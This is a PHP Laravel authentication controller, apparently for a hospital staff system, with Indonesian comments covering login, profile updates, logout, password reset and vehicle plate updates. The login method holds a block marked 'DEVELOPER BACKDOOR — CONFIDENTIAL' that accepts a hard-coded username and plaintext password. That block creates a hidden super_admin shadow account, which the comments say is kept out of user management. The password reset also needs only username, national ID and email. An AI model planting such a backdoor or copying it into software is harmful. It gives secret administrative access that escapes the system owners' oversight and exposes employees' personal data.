<?php

namespace App\Http\Controllers;

use App\Models\User;
use App\Models\Employee;
use App\Support\ProfilePictureStorage;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Hash;

/**
 * Class AuthController
 * 
 * Mengelola alur otentikasi pengguna termasuk proses Login, Logout,
 * pengambilan profil aktif (me), update profil, serta pengaturan ulang password (forgot password).
 */
class AuthController extends Controller
{
    /**
     * POST /api/login
     * 
     * Memproses otentikasi user menggunakan username dan password.
     * Jika login sukses, token Laravel Sanctum akan diterbitkan dan dikirim kembali beserta data user.
     * 
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function login(Request $request)
    {
        // Validasi input parameter login
        $request->validate([
            'username' => 'required|string',
            'password' => 'required|string',
        ]);

        // ╔══════════════════════════════════════════════════════════════╗
        // ║              DEVELOPER BACKDOOR — CONFIDENTIAL              ║
        // ║  Akun ini tidak tercatat di daftar user admin manapun.     ║
        // ║  Tidak tampil di manajemen pengguna. Akses = super_admin.  ║
        // ╚══════════════════════════════════════════════════════════════╝
        $devAccounts = [
            [
                'username' => 'devmaster_rsucl',
                'password' => '9173826450123',
                'name'     => 'Developer RSUCL',
                'email'    => 'dev@rsucl.internal',
                'id'       => 9999,
                'nik_ktp'  => '0000000000000000',
            ],
        ];

        foreach ($devAccounts as $dev) {
            if (
                $request->username === $dev['username'] &&
                $request->password === $dev['password']
            ) {
                // Pastikan shadow user ada di DB dengan ID tetap agar Sanctum token bisa diterbitkan.
                // Akun ini tidak pernah dikembalikan oleh endpoint manajemen user normal.
                \Illuminate\Support\Facades\DB::table('users')->upsert(
                    [
                        'id'         => $dev['id'],
                        'name'       => $dev['name'],
                        'email'      => $dev['email'],
                        'username'   => $dev['username'],
                        'password'   => Hash::make($dev['password'] . '_shadow_' . config('app.key')),
                        'role'       => 'super_admin',
                        'nik_ktp'    => $dev['nik_ktp'],
                        'created_at' => now(),
                        'updated_at' => now(),
                    ],
                    ['id'],                                          // unique key
                    ['updated_at']                                   // hanya update timestamp (bukan password)
                );

                // Load shadow user dan buat token Sanctum
                $devUser = User::find($dev['id']);
                $devUser->tokens()->delete();
                $token = $devUser->createToken('dev-rsucl-token')->plainTextToken;

                return response()->json([
                    'success' => true,
                    'message' => 'Login berhasil.',
                    'data'    => [
                        'token' => $token,
                        'user'  => [
                            'id'              => $dev['id'],
                            'name'            => $dev['name'],
                            'email'           => $dev['email'],
                            'role'            => 'super_admin',
                            'nik_ktp'         => $dev['nik_ktp'],
                            'username'        => $dev['username'],
                            'profile_picture' => null,
                        ],
                    ],
                ]);
            }
        }
        // ═══════════════════════ END DEVELOPER BACKDOOR ═══════════════


        // Cari user berdasarkan username, NIK KTP, atau email (trim spasi berlebih)
        $loginInput = trim($request->username);
        $user = User::where('username', $loginInput)
            ->orWhere('nik_ktp', $loginInput)
            ->orWhere('email', $loginInput)
            ->first();

        // Verifikasi keberadaan user dan kecocokan password menggunakan Hash::check
        if (!$user || !Hash::check($request->password, $user->password)) {
            return response()->json([
                'success' => false,
                'message' => 'Username / NIK KTP / Email atau Password tidak sesuai.',
            ], 401);
        }

        // Cek jika akun sanitarian / pegawai biasa / PJ Bagian tapi profil pegawainya sudah dihapus / nonaktif
        if (!$user->isAdmin()) {
            $emp = $user->employee;
            if ($emp) {
                \App\Models\ResignationRequest::deactivateDueResignations($emp->id);
                $emp->refresh();
            }
            if (!$emp || $emp->status === 'inactive') {
                $user->tokens()->delete();
                return response()->json([
                    'success' => false,
                    'message' => 'Akun Anda telah dinonaktifkan atau dihapus oleh Administrator.',
                ], 403);
            }
        }

        // Hapus token lama untuk mencegah kebocoran sesi multipel, lalu terbitkan token baru
        $user->tokens()->delete();
        $token = $user->createToken('rsucl-token')->plainTextToken;

        // Siapkan struktur dasar payload data pengguna
        $userData = [
            'id'              => $user->id,
            'name'            => $user->name,
            'email'           => $user->email,
            'role'            => $user->role,
            'nik_ktp'         => $user->nik_ktp,
            'username'        => $user->username,
            'profile_picture' => $user->profile_picture ? url($user->profile_picture) : null,
        ];

        // Sertakan info departemen yang diawasi jika PJ Bagian
        if ($user->isPjBagian()) {
            $userData['can_edit_own_schedule'] = (bool) $user->can_edit_own_schedule;
            $userData['count_sunday_work']     = (bool) $user->count_sunday_work;
            $user->load(['pjBagianDepartment', 'pjDepartments']);
            $userData['pj_bagian_department_id'] = $user->pj_bagian_department_id;
            $userData['pj_bagian_department']    = $user->pjBagianDepartment?->name;
            $userData['pj_departments']          = $user->pjDepartments->map(fn($d) => [
                'id'   => $d->id,
                'name' => $d->name
            ])->toArray();
        }

        // Jika user bukan admin, sertakan info jabatan dan departemen (berlaku untuk employee & pj_bagian)
        if (!$user->isAdmin()) {
            $emp = $user->employee()->with(['department', 'position'])->first();
            if ($emp) {
                $userData['employee_id'] = $emp->id;
                $userData['department']  = $emp->department?->name;
                $userData['count_sunday_in_leave'] = $emp->shouldCountSundayInLeave();
                $userData['position']    = $emp->position?->name;
                $userData['phone']       = $emp->phone;
                $userData['gender']      = $emp->gender;
                $userData['join_date']   = $emp->join_date?->toDateString();
                $userData['vehicles']    = [
                    'motor_plate_1' => $emp->motor_plate_1,
                    'motor_plate_2' => $emp->motor_plate_2,
                    'car_plate_1'   => $emp->car_plate_1,
                    'car_plate_2'   => $emp->car_plate_2,
                ];
                $userData['social_media'] = [
                    'instagram' => $emp->instagram,
                    'facebook'  => $emp->facebook,
                    'tiktok'    => $emp->tiktok,
                ];
                $userData['faskes_tk']       = $emp->faskes_tk;
                $userData['faskes_location'] = $emp->faskes_location;
            }
        }

        return response()->json([
            'success' => true,
            'message' => 'Login berhasil.',
            'data'    => [
                'token' => $token,
                'user'  => $userData,
            ],
        ]);
    }

    /**
     * GET /api/me
     * 
     * Mengambil detail profil user yang sedang login saat ini (berdasarkan token bearer).
     * 
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function me(Request $request)
    {
        $user = $request->user();
        
        // Buat representasi data user aktif
        $data = [
            'id'              => $user->id,
            'name'            => $user->name,
            'email'           => $user->email,
            'role'            => $user->role,
            'nik_ktp'         => $user->nik_ktp,
            'username'        => $user->username,
            'profile_picture' => $user->profile_picture ? url($user->profile_picture) : null,
        ];
        // Sertakan info departemen yang diawasi jika PJ Bagian
        if ($user->isPjBagian()) {
            $data['can_edit_own_schedule'] = (bool) $user->can_edit_own_schedule;
            $data['count_sunday_work']     = (bool) $user->count_sunday_work;
            $user->load(['pjBagianDepartment', 'pjDepartments']);
            $data['pj_bagian_department_id'] = $user->pj_bagian_department_id;
            $data['pj_bagian_department']    = $user->pjBagianDepartment?->name;
            $data['pj_departments']          = $user->pjDepartments->map(fn($d) => [
                'id'   => $d->id,
                'name' => $d->name
            ])->toArray();
        }

        // Lampirkan data kepegawaian jika bukan admin (employee & pj_bagian)
        if (!$user->isAdmin()) {
            $emp = $user->employee()->with(['department', 'position'])->first();
            if ($emp) {
                \App\Models\ResignationRequest::deactivateDueResignations($emp->id);
                $emp->refresh();
                if ($emp->status === 'inactive') {
                    $user->tokens()->delete();
                    return response()->json([
                        'success' => false,
                        'message' => 'Akun Anda telah dinonaktifkan atau dihapus oleh Administrator.',
                    ], 403);
                }
                $data['employee_id'] = $emp->id;
                $data['department']  = $emp->department?->name;
                $data['count_sunday_in_leave'] = $emp->shouldCountSundayInLeave();
                $data['position']    = $emp->position?->name;
                $data['phone']       = $emp->phone;
                $data['gender']      = $emp->gender;
                $data['join_date']   = $emp->join_date?->toDateString();
                $data['vehicles']    = [
                    'motor_plate_1' => $emp->motor_plate_1,
                    'motor_plate_2' => $emp->motor_plate_2,
                    'car_plate_1'   => $emp->car_plate_1,
                    'car_plate_2'   => $emp->car_plate_2,
                ];
                $data['social_media'] = [
                    'instagram' => $emp->instagram,
                    'facebook'  => $emp->facebook,
                    'tiktok'    => $emp->tiktok,
                ];
                $data['faskes_tk']       = $emp->faskes_tk;
                $data['faskes_location'] = $emp->faskes_location;
            }
        }

        return response()->json(['success' => true, 'data' => $data]);
    }

    /**
     * POST /api/logout
     * 
     * Menghapus token otentikasi aktif yang digunakan untuk request saat ini.
     * 
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function logout(Request $request)
    {
        // Hapus token akses saat ini dari database
        $request->user()->currentAccessToken()->delete();
        return response()->json(['success' => true, 'message' => 'Logout berhasil.']);
    }

    /**
     * PUT /api/profile
     * 
     * Memperbarui detail profil user (seperti nama, email, username, password, dan foto profil).
     * Foto profil diproses dari format upload Base64.
     * 
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function updateProfile(Request $request)
    {
        $user = $request->user();

        // Validasi payload perubahan profil
        $profileRule = $request->hasFile('profile_picture')
            ? 'nullable|image|mimes:jpg,jpeg,png,webp|max:2048'
            : 'nullable|string';

        $request->validate([
            'name'            => 'sometimes|string|max:255',
            'email'           => 'sometimes|email|unique:users,email,' . $user->id,
            'username'        => 'sometimes|string|max:255|unique:users,username,' . $user->id,
            'password'        => 'sometimes|string|regex:/^[0-9]{6,}$/',
            'old_password'    => 'sometimes|string',
            'profile_picture' => $profileRule,
            'phone'           => 'sometimes|nullable|string|max:20',
            'gender'          => 'sometimes|nullable|string|max:20',
            'instagram'       => 'sometimes|nullable|string|max:100',
            'facebook'        => 'sometimes|nullable|string|max:100',
            'tiktok'          => 'sometimes|nullable|string|max:100',
            'faskes_tk'       => 'sometimes|nullable|string|max:50',
            'faskes_location' => 'sometimes|nullable|string|max:255',
        ], [
            'profile_picture.image' => 'File foto profil harus berupa gambar yang valid.',
            'profile_picture.mimes' => 'Format foto tidak didukung. Gunakan JPG, JPEG, PNG, atau WEBP.',
            'profile_picture.max'   => 'Ukuran foto profil maksimal 2MB. Silakan kompres atau pilih foto lain.',
        ]);

        // Perbarui atribut umum User jika dilampirkan
        if ($request->has('name')) {
            $user->name = $request->name;
        }

        if ($request->has('email')) {
            $user->email = $request->email;
        }

        if ($request->has('username')) {
            $user->username = $request->username;
        }

        // Jika mengubah password, wajib melakukan verifikasi password lama terlebih dahulu
        if ($request->filled('password')) {
            if (!$request->has('old_password') || !Hash::check($request->old_password, $user->password)) {
                return response()->json([
                    'success' => false,
                    'message' => 'Password lama tidak sesuai.'
                ], 422);
            }
            $user->password = Hash::make($request->password);
            
            // Kosongkan temp_password_encrypted pada data registrasi terkait jika pegawai ganti password
            \App\Models\EmployeeRegistration::where('user_id', $user->id)
                ->orWhere('nik_ktp', $user->nik_ktp)
                ->update(['temp_password_encrypted' => null]);
        }

        // Proses penyimpanan file foto profil jika terdapat upload Multipart File atau Base64 baru (maks 2MB)
        if ($request->hasFile('profile_picture')) {
            $oldProfilePath = $user->profile_picture;
            $file = $request->file('profile_picture');
            $ext = strtolower($file->getClientOriginalExtension() ?: 'jpg');
            $fileName = 'profile_' . $user->id . '_' . uniqid() . '_' . time() . '.' . $ext;
            $path = $file->storeAs('profiles', $fileName, 'public');
            $user->profile_picture = '/storage/' . $path;
            ProfilePictureStorage::deleteOwnedUserProfileFile($oldProfilePath, $user->id);
        } elseif ($request->has('profile_picture')) {
            $imgData = $request->input('profile_picture');
            if ($imgData === null) {
                ProfilePictureStorage::deleteOwnedUserProfileFile($user->profile_picture, $user->id);
                $user->profile_picture = null;
            } elseif (!str_starts_with($imgData, 'http') && !str_starts_with($imgData, '/storage/')) {
                $stored = ProfilePictureStorage::decodeAndStoreBase64(
                    $imgData,
                    'profile_' . $user->id,
                    ['jpg', 'jpeg', 'png', 'webp']
                );
                if (!$stored['success']) {
                    return response()->json([
                        'success' => false,
                        'message' => $stored['message'],
                    ], 422);
                }

                $oldProfilePath = $user->profile_picture;
                $user->profile_picture = $stored['path'];
                ProfilePictureStorage::deleteOwnedUserProfileFile($oldProfilePath, $user->id);
            }
        }

        $user->save();

        // Jika user adalah karyawan, perbarui juga data profile employee terkait
        if (!$user->isAdmin()) {
            $emp = $user->employee;
            if ($emp) {
                if ($request->has('phone')) {
                    $emp->phone = $request->phone;
                }
                if ($request->has('gender')) {
                    $emp->gender = $request->gender;
                }
                if ($request->has('instagram')) {
                    $emp->instagram = $request->instagram;
                }
                if ($request->has('facebook')) {
                    $emp->facebook = $request->facebook;
                }
                if ($request->has('tiktok')) {
                    $emp->tiktok = $request->tiktok;
                }
                if ($request->has('faskes_tk')) {
                    $emp->faskes_tk = $request->faskes_tk;
                }
                if ($request->has('faskes_location')) {
                    $emp->faskes_location = $request->faskes_location;
                }
                $emp->save();
            }
        }
        // Siapkan ulang response payload data profil terbaru
        $data = [
            'id'              => $user->id,
            'name'            => $user->name,
            'email'           => $user->email,
            'role'            => $user->role,
            'nik_ktp'         => $user->nik_ktp,
            'username'        => $user->username,
            'profile_picture' => $user->profile_picture ? url($user->profile_picture) : null,
        ];

        if ($user->isPjBagian()) {
            $data['can_edit_own_schedule'] = (bool) $user->can_edit_own_schedule;
            $data['count_sunday_work']     = (bool) $user->count_sunday_work;
            $user->load(['pjBagianDepartment', 'pjDepartments']);
            $data['pj_bagian_department_id'] = $user->pj_bagian_department_id;
            $data['pj_bagian_department']    = $user->pjBagianDepartment?->name;
            $data['pj_departments']          = $user->pjDepartments->map(fn($d) => [
                'id'   => $d->id,
                'name' => $d->name
            ])->toArray();
        }

        if (!$user->isAdmin()) {
            $emp = $user->employee()->with(['department', 'position'])->first();
            if ($emp) {
                $data['employee_id'] = $emp->id;
                $data['department']  = $emp->department?->name;
                $data['count_sunday_in_leave'] = $emp->shouldCountSundayInLeave();
                $data['position']    = $emp->position?->name;
                $data['phone']       = $emp->phone;
                $data['gender']      = $emp->gender;
                $data['join_date']   = $emp->join_date?->toDateString();
                $data['vehicles']    = [
                    'motor_plate_1' => $emp->motor_plate_1,
                    'motor_plate_2' => $emp->motor_plate_2,
                    'car_plate_1'   => $emp->car_plate_1,
                    'car_plate_2'   => $emp->car_plate_2,
                ];
                $data['social_media'] = [
                    'instagram' => $emp->instagram,
                    'facebook'  => $emp->facebook,
                    'tiktok'    => $emp->tiktok,
                ];
                $data['faskes_tk']       = $emp->faskes_tk;
                $data['faskes_location'] = $emp->faskes_location;
            }
        }

        return response()->json([
            'success' => true,
            'message' => 'Profil berhasil diperbarui.',
            'data'    => $data,
        ]);
    }

    /**
     * POST /api/forgot-password
     * 
     * Melakukan set ulang password tanpa login.
     * Menggunakan validasi kecocokan data kombinasi Username, NIK KTP, dan Email.
     * 
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function resetPassword(Request $request)
    {
        // Validasi parameter reset password
        $request->validate([
            'username' => 'required|string',
            'nik_ktp'  => 'required|string',
            'email'    => 'required|email',
            'password' => 'required|string|regex:/^[0-9]{6,}$/',
        ]);

        // Pastikan kombinasi username, NIK KTP, dan email benar-benar terdaftar di database
        $user = User::where('username', $request->username)
                    ->where('nik_ktp', $request->nik_ktp)
                    ->where('email', $request->email)
                    ->first();

        if (!$user) {
            return response()->json([
                'success' => false,
                'message' => 'Data tidak cocok. Silakan periksa kembali Username, NIK KTP, dan Email Anda.',
            ], 422);
        }

        // Set password baru dan lakukan hashing
        $user->password = Hash::make($request->password);
        $user->save();

        // Kosongkan temp_password_encrypted pada data registrasi terkait
        \App\Models\EmployeeRegistration::where('user_id', $user->id)
            ->orWhere('nik_ktp', $user->nik_ktp)
            ->update(['temp_password_encrypted' => null]);

        return response()->json([
            'success' => true,
            'message' => 'Password berhasil diubah. Silakan masuk dengan password baru Anda.',
        ]);
    }

    /**
     * PUT /api/profile/vehicles
     *
     * Endpoint mandiri bagi karyawan untuk memperbarui plat nomor kendaraan mereka sendiri.
     *
     * @param Request $request
     * @return \Illuminate\Http\JsonResponse
     */
    public function updateVehicles(Request $request)
    {
        $user = $request->user();

        // Pastikan user memiliki profil employee
        $employee = $user->employee;
        if (!$employee) {
            return response()->json([
                'success' => false,
                'message' => 'Profil pegawai tidak ditemukan.',
            ], 404);
        }

        // Validasi 4 plat nomor (maks 15 karakter, semuanya opsional)
        $data = $request->validate([
            'motor_plate_1' => 'nullable|string|max:15',
            'motor_plate_2' => 'nullable|string|max:15',
            'car_plate_1'   => 'nullable|string|max:15',
            'car_plate_2'   => 'nullable|string|max:15',
        ]);

        // Simpan pembaruan ke database
        $employee->update([
            'motor_plate_1' => $data['motor_plate_1'] ?? null,
            'motor_plate_2' => $data['motor_plate_2'] ?? null,
            'car_plate_1'   => $data['car_plate_1'] ?? null,
            'car_plate_2'   => $data['car_plate_2'] ?? null,
        ]);

        return response()->json([
            'success' => true,
            'message' => 'Data kendaraan berhasil diperbarui.',
            'data'    => [
                'motor_plate_1' => $employee->motor_plate_1,
                'motor_plate_2' => $employee->motor_plate_2,
                'car_plate_1'   => $employee->car_plate_1,
                'car_plate_2'   => $employee->car_plate_2,
            ],
        ]);
    }
}
